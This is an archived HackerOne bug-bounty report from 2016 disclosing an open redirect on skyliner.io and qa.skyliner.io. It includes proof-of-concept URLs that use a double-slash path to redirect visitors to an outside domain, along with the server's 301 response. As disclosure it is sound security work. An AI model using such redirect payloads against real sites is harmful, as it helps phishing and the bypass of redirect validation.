---
title: "[skyliner.io / qa.skyliner.io] Open Redirect"
type: raw-vuln-report
source: hackerone
program: skyliner
platform_id: "163124"
url: https://hackerone.com/reports/163124
state: closed
published: 2016-09-29
submitted: 2016-08-24
fetched_at: 2026-11-04
immutable: true
---

# [skyliner.io / qa.skyliner.io] Open Redirect

## Report Details
- **Report ID**: 163124
- **URL**: https://hackerone.com/reports/163124
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2016-08-24T17:32:29.977Z
- **Disclosed**: 2016-09-29T17:24:12.757Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: skyliner

## Vulnerability Information
**PoC**
```
https://skyliner.io//blackfan.ru/
https://qa.skyliner.io//blackfan.ru/
```

**HTTP Response**
```
HTTP/1.1 301 Moved Permanently
Content-Length: 0
Connection: close
Date: Wed, 24 Aug 2016 17:30:39 GMT
Location: //blackfan.ru
```

https://cwe.mitre.org/data/definitions/601.html

## Attachments
No attachments
